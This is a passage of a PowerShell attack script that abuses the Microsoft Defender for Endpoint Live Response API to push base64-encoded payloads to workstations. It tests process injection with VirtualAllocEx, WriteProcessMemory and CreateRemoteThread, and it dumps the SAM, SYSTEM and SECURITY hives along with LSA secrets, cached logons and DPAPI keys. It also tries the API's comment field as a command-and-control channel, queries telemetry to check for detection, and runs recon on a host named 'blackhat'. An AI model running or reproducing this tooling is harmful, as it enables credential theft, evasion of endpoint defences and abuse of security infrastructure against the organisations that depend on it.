    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr attr, uint stackSz, IntPtr startAddr, IntPtr param, uint flags, out uint threadId);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("kernel32.dll")] public static extern uint GetLastError();
    [DllImport("ntdll.dll")] public static extern int NtQueryInformationProcess(IntPtr h, int cls, byte[] info, uint len, out uint ret);
}
"@
    $out += "  ADDTYPE=OK`n"

    $myPid = $PID

    # Test EVERY interesting access mask on parent (SenseIR)
    $parentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPid").ParentProcessId
    $parentName = (Get-Process -Id $parentPid -ErrorAction SilentlyContinue).ProcessName
    $out += "  PARENT=$parentName PID=$parentPid`n"

    $accessMasks = @{
        'PROCESS_ALL_ACCESS'        = 0x001FFFFF
        'PROCESS_VM_WRITE'          = 0x0020
        'PROCESS_VM_READ'           = 0x0010
        'PROCESS_VM_OPERATION'      = 0x0008
        'PROCESS_CREATE_THREAD'     = 0x0002
        'PROCESS_DUP_HANDLE'        = 0x0040
        'PROCESS_QUERY_INFORMATION' = 0x0400
        'PROCESS_QUERY_LIMITED'     = 0x1000
        'PROCESS_SET_INFORMATION'   = 0x0200
        'PROCESS_SUSPEND_RESUME'    = 0x0800
        'PROCESS_TERMINATE'         = 0x0001
        'READ_CONTROL'              = 0x00020000
        'SYNCHRONIZE'               = 0x00100000
    }

    foreach ($name in $accessMasks.Keys) {
        $mask = $accessMasks[$name]
        $h = [InjDeep]::OpenProcess([uint32]$mask, $false, $parentPid)
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        $status = if ($h -ne [IntPtr]::Zero) { "OK" } else { "DENIED(err=$err)" }
        $out += "  PARENT_$name=$status`n"
        if ($h -ne [IntPtr]::Zero) { [InjDeep]::CloseHandle($h) | Out-Null }
    }

    # Test injection into multiple NON-PPL targets
    $targets = @()
    $procs = Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $myPid -and $_.ProcessName -notin @('System','Idle','csrss','smss','services','lsass','MsSense','SenseIR','wininit','winlogon') } | Select-Object -First 8
    foreach ($proc in $procs) {
        $h = [InjDeep]::OpenProcess(0x001FFFFF, $false, $proc.Id)
        $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        if ($h -ne [IntPtr]::Zero) {
            # Check PPL
            $pplBuf = New-Object byte[] 1; $pplRet = 0
            [InjDeep]::NtQueryInformationProcess($h, 61, $pplBuf, 1, [ref]$pplRet) | Out-Null

            # Try VirtualAllocEx + WriteProcessMemory
            $alloc = [InjDeep]::VirtualAllocEx($h, [IntPtr]::Zero, 4096, 0x3000, 0x40)
            $allocOK = $alloc -ne [IntPtr]::Zero
            $writeOK = $false
            $crtOK = "SKIPPED"
            if ($allocOK) {
                $payload = [byte[]](0x90,0x90,0x90,0x90,0xC3)
                $wr = 0
                $writeOK = [InjDeep]::WriteProcessMemory($h, $alloc, $payload, [uint32]$payload.Length, [ref]$wr)

                # Try CreateRemoteThread (but don't actually run shellcode)
                # Use a benign address (kernel32!Sleep) to test if CRT works
                $k32 = [AB5]::LoadLibrary("kernel32.dll")
                $sleepAddr = [AB5]::GetProcAddress($k32, "Sleep")
                if ($sleepAddr -ne [IntPtr]::Zero) {
                    $threadId = 0
                    $hThread = [InjDeep]::CreateRemoteThread($h, [IntPtr]::Zero, 0, $sleepAddr, [IntPtr]::new(1), 0x4, [ref]$threadId)
                    $crtErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
                    $crtOK = if ($hThread -ne [IntPtr]::Zero) { "OK(tid=$threadId)" } else { "FAIL(err=$crtErr)" }
                    if ($hThread -ne [IntPtr]::Zero) { [InjDeep]::CloseHandle($hThread) | Out-Null }
                }
            }
            $out += "  TARGET=$($proc.ProcessName) PID=$($proc.Id) PPL=0x$($pplBuf[0].ToString('X2')) ALLOC=$allocOK WRITE=$writeOK CRT=$crtOK`n"
            [InjDeep]::CloseHandle($h) | Out-Null
        }
    }

    # Self-injection test: Can we inject into ourselves? (for in-memory code execution)
    $hSelf = [InjDeep]::OpenProcess(0x001FFFFF, $false, $myPid)
    $selfAlloc = [InjDeep]::VirtualAllocEx($hSelf, [IntPtr]::Zero, 4096, 0x3000, 0x40)
    $selfWrite = $false
    if ($selfAlloc -ne [IntPtr]::Zero) {
        $sc = [byte[]](0x90,0x90,0x90,0x90,0xC3)
        $wr = 0
        $selfWrite = [InjDeep]::WriteProcessMemory($hSelf, $selfAlloc, $sc, [uint32]$sc.Length, [ref]$wr)
    }
    $out += "  SELF_INJECT=ALLOC=$($selfAlloc -ne [IntPtr]::Zero) WRITE=$selfWrite`n"
    [InjDeep]::CloseHandle($hSelf) | Out-Null

} catch {
    $out += "  ERROR=$($_.Exception.Message)`n"
}
$out
'@

$injectDeepB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($injectDeep))
Run-Test -testName "INJECT_DEEP_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $injectDeepB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 6: CREDENTIAL EXTRACTION ON WS1 -- Pure PowerShell (no Add-Type)
# Since AMSI blocks Add-Type on ws1 (RT=True), use pure PS approach
# ============================================================
Write-Output "`n=== PHASE 6: WS1 PURE-PS CREDENTIAL EXTRACTION ==="

$credPurePS = @'
$out = ""
$out += "[CRED_PURE_PS_WS1]`n"

# No Add-Type needed -- pure PowerShell credential extraction
# 1. Reg hive save via reg.exe (external command, no AMSI issue)
$tempDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$samPath = Join-Path $tempDir "ws1_SAM.hiv"
$sysPath = Join-Path $tempDir "ws1_SYSTEM.hiv"
$secPath = Join-Path $tempDir "ws1_SECURITY.hiv"

$r1 = & reg.exe save "HKLM\SAM" $samPath /y 2>&1
$r2 = & reg.exe save "HKLM\SYSTEM" $sysPath /y 2>&1
$r3 = & reg.exe save "HKLM\SECURITY" $secPath /y 2>&1
$out += "  REG_SAVE_SAM=$r1`n"
$out += "  REG_SAVE_SYSTEM=$r2`n"
$out += "  REG_SAVE_SECURITY=$r3`n"

# Verify files
foreach ($path in @($samPath, $sysPath, $secPath)) {
    $f = Get-Item $path -ErrorAction SilentlyContinue
    if ($f) {
        $hdr = Get-Content $path -Encoding Byte -TotalCount 4 -ErrorAction SilentlyContinue
        $hdrStr = [System.Text.Encoding]::ASCII.GetString($hdr)
        $name = Split-Path $path -Leaf
        $out += "  $name SIZE=$($f.Length) HDR=$hdrStr`n"
    }
}

# 2. Boot key (all 4 parts)
$bootParts = 0
$bootData = @{}
foreach ($k in @('JD','Skew1','GBG','Data')) {
    try {
        $cls = (Get-Item "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$k" -ErrorAction Stop).GetValue('')
        if ($cls) { $bootParts++; $bootData[$k] = $cls.Length }
    } catch { $bootData[$k] = "FAIL" }
}
$out += "  BOOTKEY=$bootParts/4`n"
foreach ($k in $bootData.Keys) { $out += "    $k=$($bootData[$k])`n" }

# 3. LSA Secrets
try {
    $secrets = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -ErrorAction Stop
    $out += "  LSA_SECRETS=$($secrets.Count)`n"
    foreach ($s in $secrets) {
        $out += "    SECRET=$($s.PSChildName)`n"
        # Read CurrVal for each
        try {
            $currVal = Get-ItemProperty "$($s.PSPath)\CurrVal" -ErrorAction Stop
            $out += "      CURRVAL_PROPS=$($currVal.PSObject.Properties.Count)`n"
        } catch {}
    }
} catch { $out += "  LSA_SECRETS_FAIL=$($_.Exception.Message)`n" }

# 4. Cached domain logons
try {
    $cache = Get-ItemProperty "HKLM:\SECURITY\Cache" -ErrorAction Stop
    $nlEntries = $cache.PSObject.Properties | Where-Object { $_.Name -match '^NL\$\d+' }
    $nonEmpty = $nlEntries | Where-Object { $_.Value -and $_.Value.Length -gt 100 }
    $out += "  CACHED_ENTRIES=$($nlEntries.Count) NON_EMPTY=$($nonEmpty.Count)`n"
    foreach ($nl in ($nonEmpty | Select-Object -First 3)) {
        $hexHead = ($nl.Value[0..15] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        $out += "    $($nl.Name) SIZE=$($nl.Value.Length) HEAD=$hexHead`n"
    }
} catch { $out += "  CACHE_FAIL=$($_.Exception.Message)`n" }

# 5. DPAPI master keys
$dpapiDir = "C:\Windows\System32\Microsoft\Protect\S-1-5-18"
$masterKeys = Get-ChildItem $dpapiDir -Recurse -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^[0-9a-f-]{36}$' }
$out += "  DPAPI_MASTER_KEYS=$($masterKeys.Count)`n"

# 6. Credential vault
$vaultDir = "C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Vault"
$vaultFiles = Get-ChildItem $vaultDir -Recurse -ErrorAction SilentlyContinue
$out += "  VAULT_FILES=$($vaultFiles.Count)`n"

# 7. LSASS info (without P/Invoke)
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$out += "  LSASS_PID=$($lsass.Id)`n"
$out += "  LSASS_WS=$([Math]::Round($lsass.WorkingSet64/1MB))MB`n"
$out += "  LSASS_MODULES=$($lsass.Modules.Count)`n"

# 8. Defender exclusions (readable via registry)
try {
    $exclPaths = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths" -ErrorAction SilentlyContinue).PSObject.Properties | Where-Object { $_.Name -ne 'PSPath' -and $_.Name -ne 'PSParentPath' -and $_.Name -ne 'PSChildName' -and $_.Name -ne 'PSDrive' -and $_.Name -ne 'PSProvider' }
    $out += "  EXCLUSION_PATHS=$($exclPaths.Count)`n"
    foreach ($e in $exclPaths) { $out += "    EXCL_PATH=$($e.Name)`n" }
} catch {}

$out
'@

$credPureB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($credPurePS))
Run-Test -testName "CRED_PURE_WS1" -machineId $ws1 -scriptName "st3_b64exec.ps1" -args_val $credPureB64 -timeoutSec 180
Start-Sleep -Seconds 10

# ============================================================
# Phase 7: MULTI-COMMAND API STRESS -- Push API limits
# ============================================================
Write-Output "`n=== PHASE 7: API STRESS & MULTI-COMMAND ==="

# 7a: Multi-command in single API call
Write-Output "[MULTI_CMD] Testing multi-command API call..."
try {
    $multiBody = @{
        Commands = @(
            @{
                type = 'RunScript'
                params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI_CMD_1_OK"')) })
            },
            @{
                type = 'RunScript'
                params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "MULTI_CMD_2_OK"')) })
            }
        )
        Comment = "iter13_multi"
    } | ConvertTo-Json -Depth 5
    $multiResp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$ws3/runliveresponse" `
        -Headers $headers -Method POST -Body $multiBody -ContentType 'application/json'
    $results['MULTI_CMD'] = @{ Status = 'Submitted'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "ActionId=$($multiResp.id)" }
    $multiResult = Wait-LRResult -actionId $multiResp.id -timeoutSec 120
    # Try to get output for BOTH commands
    $out1 = Get-LROutput -actionId $multiResp.id
    try {
        $dl2 = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($multiResp.id)/GetLiveResponseResultDownloadLink(index=1)" -Headers $headers -Method GET
        $raw2 = Invoke-RestMethod -Uri $dl2.value -Method GET
        $out2 = if ($raw2.PSObject.Properties['script_output']) { $raw2.script_output } else { $raw2 | Out-String }
    } catch { $out2 = "INDEX_1_FAIL: $($_.Exception.Message)" }
    $results['MULTI_CMD'] = @{
        Status = $multiResult.status
        Timestamp = (Get-Date -Format 'HH:mm:ss')
        Output = "CMD1=$out1`nCMD2=$out2"
    }
    Write-Output "[MULTI_CMD] $($multiResult.status)"
} catch {
    $errBody = $null
    try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
    $results['MULTI_CMD'] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "ERR=$($_.Exception.Message) BODY=$errBody" }
    Write-Output "[MULTI_CMD] FAIL"
}
Start-Sleep -Seconds 10

# 7b: Description field as C2 channel -- upload B64 in comment, read from target
Write-Output "[DESC_C2] Testing Description field C2..."
$descPayload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "DESC_C2_EXEC_OK pid=$PID host=$env:COMPUTERNAME"'))
$descC2Script = @'
$out = ""
$out += "[DESC_C2_RECV]`n"
# Read our own action to get the Comment field
$actionId = $env:MDE_ACTION_ID
$out += "  ACTION_ID_ENV=$actionId`n"
# Alternative: scan the PSScriptOutputs for our session ID
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$files = Get-ChildItem $outDir -Filter "PSScript_Transcript_*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if ($files) {
    $content = Get-Content $files.FullName -Raw -ErrorAction SilentlyContinue
    # The transcript contains our command line which includes the B64 payload
    $out += "  TRANSCRIPT_SIZE=$($content.Length)`n"
}
$out
'@
$descC2B64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($descC2Script))
Run-Test -testName "DESC_C2_WS3" -machineId $ws3 -scriptName "st3_b64exec.ps1" -args_val $descC2B64 -timeoutSec 120
Start-Sleep -Seconds 10

# ============================================================
# Phase 8: ADVANCED HUNTING -- COMPREHENSIVE OPSEC AUDIT
# ============================================================
Write-Output "`n=== PHASE 8: AH OPSEC AUDIT ==="

$ahQueries = @{
    'AH_ALL_ALERTS_24H' = "AlertInfo | where Timestamp > ago(24h) | summarize AlertCount=count() by Title, Severity, Category | sort by AlertCount desc | take 25"
    'AH_LR_PROCESS_TREE' = "DeviceProcessEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName == 'SenseIR.exe' or InitiatingProcessParentFileName == 'SenseIR.exe' | summarize count() by DeviceName, FileName, ProcessCommandLine | sort by count_ desc | take 20"
    'AH_INJECTION_APIS' = "DeviceEvents | where Timestamp > ago(2h) | where ActionType in ('NtAllocateVirtualMemoryApiCall','NtProtectVirtualMemoryApiCall','NtMapViewOfSectionApiCall','CreateRemoteThreadApiCall','QueueUserApcRemoteApiCall','NtWriteVirtualMemoryApiCall') | summarize count() by DeviceName, ActionType, InitiatingProcessFileName | sort by count_ desc | take 20"
    'AH_CRED_ACCESS' = "DeviceEvents | where Timestamp > ago(24h) | where ActionType in ('OpenProcessApiCall','ReadProcessMemoryApiCall') | where FileName == 'lsass.exe' or InitiatingProcessFileName has 'powershell' | summarize count() by DeviceName, ActionType, FileName, InitiatingProcessFileName | sort by count_ desc | take 20"
    'AH_REG_HIVE_ACCESS' = "DeviceRegistryEvents | where Timestamp > ago(24h) | where RegistryKey has_any ('SAM','SECURITY','SYSTEM') and ActionType == 'RegistryValueSet' | summarize count() by DeviceName, RegistryKey, ActionType | take 20"
    'AH_FILE_MODS_LR' = "DeviceFileEvents | where Timestamp > ago(2h) | where FolderPath has 'Windows Defender Advanced Threat Protection' | summarize count() by DeviceName, FileName, ActionType, FolderPath | sort by count_ desc | take 20"
    'AH_AMSI_EVENTS' = "DeviceEvents | where Timestamp > ago(24h) | where ActionType has 'amsi' or ActionType has 'Amsi' or AdditionalFields has 'amsi' | summarize count() by DeviceName, ActionType | take 20"
    'AH_DEFENDER_TAMPER' = "DeviceRegistryEvents | where Timestamp > ago(24h) | where RegistryKey has 'Windows Defender' and ActionType == 'RegistryValueSet' | where RegistryValueName in ('DisableRealtimeMonitoring','DisableBehaviorMonitoring','DisableAntiSpyware') | summarize count() by DeviceName, RegistryKey, RegistryValueName, RegistryValueData | take 20"
    'AH_NETWORK_CONNS' = "DeviceNetworkEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe','SenseIR.exe') | summarize count() by DeviceName, RemoteIP, RemotePort, InitiatingProcessFileName | sort by count_ desc | take 20"
    'AH_SCHTASK_EVENTS' = "DeviceEvents | where Timestamp > ago(24h) | where ActionType in ('ScheduledTaskCreated','ScheduledTaskUpdated','ScheduledTaskDeleted') | summarize count() by DeviceName, ActionType, FileName | take 20"
}

foreach ($queryName in $ahQueries.Keys) {
    Write-Output "  [$queryName] Running..."
    try {
        $queryBody = @{ Query = $ahQueries[$queryName] } | ConvertTo-Json
        $queryResult = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $queryBody -ContentType 'application/json'
        $rowCount = $queryResult.Results.Count
        $outputStr = "Rows=$rowCount`n"
        foreach ($row in ($queryResult.Results | Select-Object -First 10)) {
            $outputStr += "  $($row | ConvertTo-Json -Compress)`n"
        }
        $results[$queryName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $outputStr }
        Write-Output "  [$queryName] $rowCount rows"
    } catch {
        $results[$queryName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "  [$queryName] FAIL: $($_.Exception.Message)"
    }
    Start-Sleep -Seconds 3
}

# ============================================================
# Phase 9: BLACKHAT MACHINE -- Test on Win11 25H2
# ============================================================
Write-Output "`n=== PHASE 9: BLACKHAT (Win11 25H2) ==="

$blackhatTest = @'
$out = ""
$out += "[BLACKHAT_RECON]`n"

# Full recon
$out += "  HOST=$env:COMPUTERNAME`n"
$out += "  USER=$env:USERNAME`n"
$out += "  PID=$PID`n"
$out += "  OS=$([Environment]::OSVersion.VersionString)`n"
$out += "  BUILD=$((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').CurrentBuild)`n"
$out += "  UBR=$((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').UBR)`n"
$out += "  DISPLAY_VER=$((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion').DisplayVersion)`n"

# Defender status
try {
    $mp = Get-MpComputerStatus
    $out += "  RT=$($mp.RealTimeProtectionEnabled) BM=$($mp.BehaviorMonitorEnabled)`n"
    $out += "  TAMPER=$($mp.IsTamperProtected) IOAV=$($mp.IoavProtectionEnabled)`n"
    $out += "  ENGINE=$($mp.AMEngineVersion) PRODUCT=$($mp.AMProductVersion)`n"
    $out += "  SIG=$($mp.AntivirusSignatureVersion)`n"
} catch { $out += "  DEFENDER_FAIL=$($_.Exception.Message)`n" }

# LSASS PPL
$lsass = Get-Process lsass -ErrorAction SilentlyContinue
$out += "  LSASS_PID=$($lsass.Id) WS=$([Math]::Round($lsass.WorkingSet64/1MB))MB`n"

# Execution context
$out += "  EXEC_POLICY=$(Get-ExecutionPolicy)`n"
$out += "  LANG_MODE=$($ExecutionContext.SessionState.LanguageMode)`n"
$out += "  PS_VERSION=$($PSVersionTable.PSVersion)`n"

# Process tree
$myWmi = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
$parentPid = $myWmi.ParentProcessId
$parentWmi = Get-CimInstance Win32_Process -Filter "ProcessId=$parentPid" -ErrorAction SilentlyContinue
$out += "  PARENT=$($parentWmi.Name) PID=$parentPid`n"
$out += "  PARENT_CMD=$($parentWmi.CommandLine)`n"

# Network
$ips = Get-NetIPAddress -ErrorAction SilentlyContinue | Where-Object { $_.AddressFamily -eq 'IPv4' -and $_.IPAddress -ne '127.0.0.1' }
foreach ($ip in $ips) { $out += "  IP=$($ip.IPAddress)/$($ip.PrefixLength)`n" }

# Privileges
$privCount = (whoami /priv 2>$null | Select-String 'Se[A-Z]').Count
$out += "  PRIVILEGES=$privCount`n"

# ASR rules
try {
    $asr = (Get-MpPreference).AttackSurfaceReductionRules_Ids
    $out += "  ASR_RULES=$($asr.Count)`n"
} catch { $out += "  ASR=FAIL`n" }

$out
'@

$blackhatB64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($blackhatTest))
Run-Test -testName "BLACKHAT_RECON" -machineId $blackhat -scriptName "st3_b64exec.ps1" -args_val $blackhatB64 -timeoutSec 120

# ============================================================
# SAVE RESULTS
# ============================================================
Write-Output "`n=== ITER13 COMPLETE ==="
$duration = (Get-Date) - $startTime
Write-Output "Duration: $($duration.ToString('hh\:mm\:ss'))"

$passCount = ($results.Values | Where-Object { $_.Status -eq 'Succeeded' }).Count
$failCount = ($results.Values | Where-Object { $_.Status -ne 'Succeeded' }).Count
$totalCount = $results.Count
Write-Output "Tests: $totalCount"
Write-Output "PASSED: $passCount  FAILED: $failCount"

foreach ($k in ($results.Keys | Sort-Object)) {
    Write-Output "  $k : $($results[$k].Status) at $($results[$k].Timestamp)"
}

$json = $results | ConvertTo-Json -Depth 5
$json | Out-File -FilePath 'C:\Users\akefa\.claude\plans\iter13_results.txt' -Encoding Unicode
Write-Output "Results saved to iter13_results.txt"
